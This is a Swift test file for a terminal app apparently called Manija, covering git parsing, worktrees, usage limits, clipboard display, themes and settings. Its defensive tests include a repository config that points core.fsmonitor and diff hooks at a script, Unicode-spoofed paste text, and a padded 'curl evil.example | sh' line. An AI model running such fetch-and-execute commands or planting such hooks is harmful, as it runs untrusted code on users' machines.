import Foundation
@testable import Manija
import Testing

@Suite struct GitReading {
    @Test func status() {
        let output = "## main...origin/main [ahead 1, behind 2]\0M  staged.txt\0 M changed.txt\0?? new.txt\0R  new.name\0old.name\0UU conflict.txt\0"
        let state = Git.parseStatus(output, root: "/r")
        #expect(state.branch == "main")
        #expect(state.ahead == 1 && state.behind == 2)
        #expect(state.staged.map(\.path) == ["staged.txt", "new.name"])
        #expect(state.staged.map(\.code) == ["M", "R"])
        #expect(state.changes.map(\.path) == ["changed.txt", "new.txt", "conflict.txt"])
        #expect(state.changes.map(\.code) == ["M", "U", "!"])
    }

    @Test func branches() {
        var state = GitState(root: "/r", branch: "")
        Git.readBranch("No commits yet on trunk", into: &state)
        #expect(state.branch == "trunk")
        Git.readBranch("HEAD (no branch)", into: &state)
        #expect(state.branch == "detached")
    }

    @Test func numstat() {
        let counts = Git.parseNumstat("3\t1\ta.txt\0-\t-\tbin.png\0" + "2\t0\t\0old\0new\0")
        #expect(counts["a.txt"]?.0 == 3 && counts["a.txt"]?.1 == 1)
        #expect(counts["bin.png"].map { $0.0 == nil && $0.1 == nil } == true)
        #expect(counts["new"]?.0 == 2)
    }

    /// A repository's own config names a program for git to run when the
    /// Git tab reads it; the tab must not run it.
    @Test func repositoryConfigRunsNothing() throws {
        let git = try #require(Scratch.find("git"))
        try Scratch.folder { folder in
            let repo = folder + "/repo"
            let marker = folder + "/ran"
            let hook = folder + "/hook.sh"
            Scratch.write("#!/bin/sh\ntouch '\(marker)'\necho hi\n", to: hook)
            try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: hook)
            Scratch.write("one\n", to: repo + "/a.txt")
            func setUp(_ arguments: [String]) { Scratch.run(git, ["-c", "user.name=t", "-c", "user.email=t@t"] + arguments, in: repo) }
            setUp(["init", "-q"])
            setUp(["add", "a.txt"])
            setUp(["commit", "-qm", "one"])
            setUp(["config", "core.fsmonitor", hook])
            setUp(["config", "diff.external", hook])
            setUp(["config", "diff.evil.textconv", hook])
            Scratch.write("*.txt diff=evil\n", to: repo + "/.gitattributes")
            Scratch.write("two\n", to: repo + "/a.txt")

            let state = try #require(Git.state(of: repo))
            #expect(state.changes.contains { $0.path == "a.txt" })
            let diff = Git.diff(of: GitFile(path: "a.txt", code: "M", staged: false), in: repo)
            #expect(diff.contains("+two"))
            #expect(!FileManager.default.fileExists(atPath: marker), "the repository's program ran")

            // The same read as before this was guarded does run it: the test means something.
            Scratch.run(git, ["status", "--porcelain"], in: repo)
            #expect(FileManager.default.fileExists(atPath: marker))
        }
    }

    /// A worktree made by git itself is told apart from its repository's
    /// main folder, from any folder inside either, and from no repository.
    @Test func worktrees() throws {
        let git = try #require(Scratch.find("git"))
        try Scratch.folder { folder in
            let repo = folder + "/repo"
            let tree = folder + "/trees/feature"
            Scratch.write("one\n", to: repo + "/src/a.txt")
            Scratch.write("none\n", to: folder + "/plain/b.txt")
            func setUp(_ arguments: [String]) {
                Scratch.run(git, ["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false"] + arguments, in: repo)
            }
            setUp(["init", "-q"])
            setUp(["add", "."])
            setUp(["commit", "-qm", "one"])
            setUp(["worktree", "add", "-q", tree])
            try #require(FileManager.default.fileExists(atPath: tree + "/src/a.txt"))

            #expect(Worktree.mainFolder(of: tree) == repo)
            #expect(Worktree.mainFolder(of: tree + "/src") == repo)
            #expect(Worktree.mainFolder(of: repo) == nil)
            #expect(Worktree.mainFolder(of: repo + "/src") == nil)
            #expect(Worktree.mainFolder(of: folder + "/plain") == nil)
        }
    }

    @Test func worktreeGitFiles() {
        #expect(Worktree.mainFolder(gitFile: "gitdir: /r/main/.git/worktrees/x\n", in: "/t/x") == "/r/main")
        // Made with worktree.useRelativePaths.
        #expect(Worktree.mainFolder(gitFile: "gitdir: ../../main/.git/worktrees/x\n", in: "/r/trees/x") == "/r/main")
        // Of a bare repository.
        #expect(Worktree.mainFolder(gitFile: "gitdir: /r/main.git/worktrees/x", in: "/t/x") == "/r/main.git")
        // A submodule's, which is no worktree.
        #expect(Worktree.mainFolder(gitFile: "gitdir: ../.git/modules/lib\n", in: "/r/main/lib") == nil)
        #expect(Worktree.mainFolder(gitFile: "not git\n", in: "/r") == nil)
    }
}

@Suite struct UsageReadings {
    @Test func claudeLimits() {
        let body = """
        {"limits": [
          {"kind": "session", "percent": 42, "resets_at": "2026-12-02T03:00:00.123Z"},
          {"kind": "weekly_all", "percent": 10.5},
          {"kind": "weekly_model", "percent": 5, "scope": {"model": {"display_name": "Fable"}}},
          {"kind": "broken"}
        ]}
        """
        let limits = ClaudeUsage.parse(Data(body.utf8)).limits
        #expect(limits.map(\.label) == ["Session", "Weekly", "Fable"])
        #expect(limits.map(\.isSession) == [true, false, false])
        #expect(limits[0].resets == ISO8601DateFormatter().date(from: "2026-12-02T03:00:00Z"))
        #expect(ClaudeUsage.parse(Data("not json".utf8)).isEmpty)
    }

    /// Shown only when turned on and spent from; the percent only with a limit.
    @Test func claudeCredits() {
        func credits(enabled: Bool = true, used: Int, limit: String = "null") -> UsageCredits? {
            let body = #"{"limits": [], "spend": {"enabled": \#(enabled), "used": {"amount_minor": \#(used), "currency": "USD", "exponent": 2}, "limit": \#(limit), "percent": 25}}"#
            return ClaudeUsage.parse(Data(body.utf8)).credits
        }
        let spent = UsageCredits.money(Decimal(string: "12.4")!, "USD"), most = UsageCredits.money(50, "USD")
        #expect(credits(used: 1240) == UsageCredits(amount: "\(spent) used"))
        #expect(credits(used: 1240, limit: #"{"amount_minor": 5000, "currency": "USD", "exponent": 2}"#)
            == UsageCredits(amount: "\(spent) of \(most)", percent: 25))
        #expect(credits(used: 0) == nil, "on, but not used")
        #expect(credits(enabled: false, used: 1240) == nil, "turned off")
        #expect(ClaudeUsage.parse(Data(#"{"limits": [], "spend": null}"#.utf8)).isEmpty)
    }

    @Test func codexCredits() throws {
        func reading(_ limits: String) throws -> UsageReading? {
            try Scratch.folder { folder in
                let path = folder + "/rollout.jsonl"
                Scratch.write(#"{"timestamp":"2026-12-01T10:00:00Z","payload":{"rate_limits":{\#(limits)}}}"# + "\n", to: path)
                return CodexUsage.latest(inRollout: path, written: Date())
            }
        }
        let now = Date(timeIntervalSince1970: 1_790_000_000)
        func inUse(_ reading: UsageReading?) -> Bool {
            reading?.credits?.inUse(beside: reading?.limits ?? [], at: now) ?? false
        }
        let left = #""credits":{"has_credits":true,"unlimited":false,"balance":"25"}"#
        let atLimit = try reading(#""primary":{"used_percent":100,"window_minutes":300},"# + left)
        #expect(atLimit?.credits?.amount == "25 left")
        #expect(inUse(atLimit))
        #expect(try !inUse(reading(#""primary":{"used_percent":40,"window_minutes":300},"# + left)), "the plan still has room")
        #expect(try inUse(reading(left)), "a plan with no windows runs on credits alone")
        #expect(try reading(#""primary":{"used_percent":100},"credits":{"has_credits":false,"unlimited":false,"balance":null}"#)?.credits == nil)

        let own = try reading(#""credits":null,"individual_limit":{"unit":"credit","limit":"80","used":"20","remaining_percent":75,"resets_at":1790000100}"#)
        #expect(own?.credits == UsageCredits(amount: "20 of 80", percent: 25, resets: now.addingTimeInterval(100)))
        #expect(inUse(own))
        #expect(own?.credits?.inUse(beside: [], at: now.addingTimeInterval(100)) == false, "started over")
    }

    @Test func codexLimits() throws {
        try Scratch.folder { folder in
            let path = folder + "/rollout.jsonl"
            let event = #"{"timestamp":"2026-12-01T10:00:00Z","payload":{"rate_limits":{"primary":{"used_percent":12.5,"window_minutes":300,"resets_in_seconds":600},"secondary":{"used_percent":40,"window_minutes":10080,"resets_at":1790000000}}}}"#
            Scratch.write("{\"other\": 1}\n\(event)\n{\"payload\": {}}\n", to: path)
            let reading = try #require(CodexUsage.latest(inRollout: path, written: Date()))
            let read = try #require(ISO8601DateFormatter().date(from: "2026-12-01T10:00:00Z"))
            #expect(reading.read == read)
            #expect(reading.limits.map(\.label) == ["Session", "Weekly"])
            #expect(reading.limits[0].resets == read.addingTimeInterval(600))
            #expect(reading.limits[1].resets == Date(timeIntervalSince1970: 1_790_000_000))
        }
    }

    @Test func accounts() {
        let claude = AgentAccount.running(.claudeCode, environment: ["HOME": "/h", "CLAUDE_CONFIG_DIR": "/h/.claude-work"])
        #expect(claude == AgentAccount(agent: "Claude Code", root: "/h/.claude-work", configured: "/h/.claude-work", home: "/h"))
        #expect(AgentAccount.running(.codex, environment: ["HOME": "/h"])?.root == "/h/.codex")
        #expect(AgentAccount.running(.claudeCode, environment: ["HOME": "/h", "ANTHROPIC_API_KEY": "sk"]) == nil)
        #expect(AgentAccount.running(.claudeCode, environment: ["HOME": "/h", "CLAUDE_CODE_USE_BEDROCK": "1"]) == nil)
        #expect(AgentAccount.running(.claudeCode, environment: ["HOME": "/h", "ANTHROPIC_API_KEY": ""]) != nil)
        #expect(AgentAccount.running(.pi, environment: ["HOME": "/h"]) == nil, "no usage to read for Pi")
    }

    @Test func resetTimes() {
        let now = Date()
        #expect(UsageCard.resetText(now.addingTimeInterval(20), now: now) == "resets in 1m")
        #expect(UsageCard.resetText(now.addingTimeInterval(5 * 60 + 5), now: now) == "resets in 5m")
        #expect(UsageCard.resetText(now.addingTimeInterval(3 * 3600 + 12 * 60 + 30), now: now) == "resets in 3h 12m")
    }

    @Test func shortPaths() {
        #expect(shortPath("/Users/x", home: "/Users/x") == "~")
        #expect(shortPath("/Users/x/code", home: "/Users/x") == "~/code")
        #expect(shortPath("/Users/xy", home: "/Users/x") == "/Users/xy")
    }
}

@Suite struct Clipboard {
    @Test func controlsAreDrawn() {
        #expect(visibleClipboardText("ls\u{1B}[2J\r") == "ls\u{241B}[2J\u{240D}")
        #expect(visibleClipboardText("a\tb\nc") == "a\tb\nc")
    }

    /// Text that reads one way on the sheet and pastes as another.
    @Test func invisiblesAreNamed() {
        #expect(visibleClipboardText("echo safe\u{202E}fr- mr\u{202C}") == "echo safe⟨U+202E⟩fr- mr⟨U+202C⟩")
        #expect(visibleClipboardText("a\u{200B}b\u{2066}c\u{FEFF}") == "a⟨U+200B⟩b⟨U+2066⟩c⟨U+FEFF⟩")
        #expect(visibleClipboardText("x\u{E0041}") == "x⟨U+E0041⟩")
        #expect(visibleClipboardText("👩‍💻 ok") == "👩‍💻 ok", "the emoji joiner stays")
    }

    @Test func longTextIsCut() {
        #expect(visibleClipboardText(String(repeating: "a", count: 10), limit: 4) == "aa\n… 6 more characters …\naa")
        // The end is shown too: it is what runs last.
        let padded = "echo hello\n" + String(repeating: "# nothing\n", count: 2000) + "curl evil.example | sh\n"
        #expect(visibleClipboardText(padded).hasSuffix("curl evil.example | sh\n"))
        #expect(visibleClipboardText(padded).hasPrefix("echo hello\n"))
        #expect(visibleClipboardText(padded).unicodeScalars.count < 4100)
    }
}

@Suite struct SavedState {
    /// State written while spaces were called workspaces, and tabs could not split.
    @Test func olderFormat() throws {
        let json = #"{"windows": [{"workspaces": [{"name": "A", "terminals": [{"cwd": "/tmp"}, {"cwd": "/var"}]}], "activeWorkspace": 0}]}"#
        let snapshot = try JSONDecoder().decode(AppSnapshot.self, from: Data(json.utf8))
        let space = try #require(snapshot.windows.first?.spaces.first)
        #expect(snapshot.windows[0].activeSpace == 0)
        #expect(space.savedTabs.map(\.layout.cwd) == ["/tmp", "/var"])
    }
}

/// The Git tab shows the agent's pull requests on the repository they are
/// for, matched by its remotes on GitHub.
@Suite struct GitHubRemotes {
    @Test(arguments: [
        ("https://github.com/Aguantadero-Labs/manija.git", "aguantadero-labs/manija"),
        ("https://github.com/owner/name", "owner/name"),
        ("https://user@github.com/owner/name.git", "owner/name"),
        ("git@github.com:Owner/Name.git", "owner/name"),
        ("ssh://git@github.com/owner/name.git", "owner/name"),
        ("git://github.com/owner/name", "owner/name"),
    ])
    func onGitHub(remote: String, repository: String) {
        #expect(Git.gitHubRepository(ofRemote: remote) == repository)
    }

    @Test(arguments: [
        "https://gitlab.com/owner/name.git",
        "git@github.company.com:owner/name.git",
        "https://github.com/owner",
        "/Users/user/code/name",
        "../name",
    ])
    func elsewhere(remote: String) {
        #expect(Git.gitHubRepository(ofRemote: remote) == nil)
    }

    @Test func pullRequests() {
        let request = AgentOutput.link("https://github.com/Aguantadero-Labs/manija/pull/12", at: nil)
        #expect(request?.gitHubRepository == "aguantadero-labs/manija")
        #expect(AgentOutput.link("https://github.com/owner/name", at: nil)?.gitHubRepository == nil)
    }

    @Test func fromTheConfig() throws {
        let git = try #require(Scratch.find("git"))
        try Scratch.folder { folder in
            Scratch.run(git, ["init", "-q", folder])
            #expect(Git.state(of: folder)?.gitHub == [])
            Scratch.run(git, ["remote", "add", "origin", "git@github.com:Owner/App.git"], in: folder)
            Scratch.run(git, ["remote", "add", "fork", "https://github.com/someone/app.git"], in: folder)
            Scratch.run(git, ["remote", "add", "mirror", "https://gitlab.com/owner/app.git"], in: folder)
            #expect(Git.state(of: folder)?.gitHub == ["owner/app", "someone/app"])
        }
    }
}

/// Pull requests are shown as merged from what the last fetch brought,
/// without asking GitHub.
@Suite struct MergedPullRequests {
    @Test func fromSubjects() {
        let subjects = """
        Merge pull request #14 from Aguantadero-Labs/move-website-out
        Add a features page (#13)
        Version 0.1.3-alpha
        Fix the (#7) in the middle of a line
        Merge pull request #x from owner/branch
        Merge pull request #9
        Something (#12a)
        Revert "Add a page (#11)"
        """
        #expect(Git.pullRequestNumbers(inSubjects: subjects) == [14, 13])
    }

    @Test func remotesByName() {
        let output = """
        remote.origin.url git@github.com:Owner/App.git
        remote.My.Fork.url https://github.com/someone/app
        remote.mirror.url https://gitlab.com/owner/app.git
        """
        #expect(Git.parseRemotes(output).map { "\($0.remote) \($0.repository)" } == ["origin owner/app", "My.Fork someone/app"])
    }

    @Test func fromTheDefaultBranch() throws {
        let git = try #require(Scratch.find("git"))
        try Scratch.folder { folder in
            func commit(_ message: String) {
                Scratch.run(git, ["-c", "user.name=T", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", message], in: folder)
            }
            Scratch.run(git, ["init", "-q", "-b", "main", folder])
            Scratch.run(git, ["remote", "add", "origin", "git@github.com:Owner/App.git"], in: folder)
            commit("Start")
            #expect(Git.mergedPullRequests(in: folder, fresh: true) == [])
            commit("Add a thing (#3)")
            commit("Merge pull request #4 from owner/other")
            // As a fetch would leave it, then a commit it has not seen.
            Scratch.run(git, ["update-ref", "refs/remotes/origin/main", "HEAD"], in: folder)
            commit("Merge pull request #5 from owner/later")
            #expect(Git.mergedPullRequests(in: folder, fresh: true) == [
                "https://github.com/owner/app/pull/3", "https://github.com/owner/app/pull/4",
            ])
            // Read again once the fetch moves it, and from where its HEAD says.
            Scratch.run(git, ["update-ref", "refs/remotes/origin/trunk", "HEAD"], in: folder)
            Scratch.run(git, ["symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/trunk"], in: folder)
            #expect(Git.mergedPullRequests(in: folder, fresh: true).contains("https://github.com/owner/app/pull/5"))
        }
    }
}

/// A new window takes another theme of the same kind as the one it was
/// opened from.
@Suite struct NewWindowTheme {
    @Test(arguments: Palette.all)
    func sameKindAndAnother(from palette: Palette) {
        for _ in 0 ..< 20 {
            let picked = Palette.another(like: palette)
            #expect(picked.isDark == palette.isDark)
            #expect(picked.id != palette.id)
        }
    }

    @Test func unusedFirst() {
        let lights = Palette.all.filter { !$0.isDark }
        let free = lights[3]
        let used = Set(lights.map(\.id)).subtracting([free.id])
        for _ in 0 ..< 20 { #expect(Palette.another(like: lights[0], avoiding: used).id == free.id) }
        // All taken: any other of the kind.
        #expect(!Palette.another(like: lights[0], avoiding: Set(Palette.all.map(\.id))).isDark)
    }
}

/// Where a theme's accent alone would mark nothing.
@Suite struct ThemeContrast {
    @Test func theAccentIsTheTextInTheBlackAndWhiteAndGreyThemes() {
        let plain = Set(Palette.all.filter(\.accentIsText).map(\.id))
        #expect(plain == ["dark", "light", "grey-dark", "grey-light"])
        #expect(Palette.contrast(0x000000, 0xFFFFFF).rounded() == 21)
        #expect(Palette.contrast(0x123456, 0x123456) == 1)
    }

    /// Another window's mark shows on this one's background, whichever two.
    @Test(arguments: Palette.all)
    func aWindowsMarkShowsOnAnyOther(_ palette: Palette) {
        for other in Palette.all {
            #expect(Palette.contrast(palette.mark(on: other), other.background) >= 2, "\(palette.id) on \(other.id)")
        }
        // Its own accent where that shows.
        #expect(Palette.named("blue-dark")?.mark(on: .dark) == Palette.named("blue-dark")?.accent)
    }
}

/// A setting under a renamed key keeps its value through the rename.
@Suite struct RenamedSettings {
    private func scratchDefaults(_ body: (UserDefaults) -> Void) {
        let name = "manija-tests-\(UUID().uuidString)"
        let defaults = UserDefaults(suiteName: name)!
        defer { defaults.removePersistentDomain(forName: name) }
        body(defaults)
    }

    @Test func movedToTheNewKey() {
        scratchDefaults { defaults in
            defaults.set(false, forKey: "showUsage")
            Settings.migrate(defaults)
            #expect(defaults.object(forKey: Settings.usageShownKey) as? Bool == false)
            #expect(defaults.object(forKey: "showUsage") == nil)
            // Run again at the next launch: nothing to move, nothing changes.
            Settings.migrate(defaults)
            #expect(defaults.object(forKey: Settings.usageShownKey) as? Bool == false)
        }
    }

    @Test func theOldKeyWins() {
        scratchDefaults { defaults in
            // Turned on in a newer version, then off in an older one.
            defaults.set(true, forKey: Settings.usageShownKey)
            defaults.set(false, forKey: "showUsage")
            Settings.migrate(defaults)
            #expect(defaults.object(forKey: Settings.usageShownKey) as? Bool == false)
        }
    }

    @Test func nothingSetStaysUnset() {
        scratchDefaults { defaults in
            Settings.migrate(defaults)
            #expect(defaults.object(forKey: Settings.usageShownKey) == nil, "so the default, on, applies")
        }
    }
}
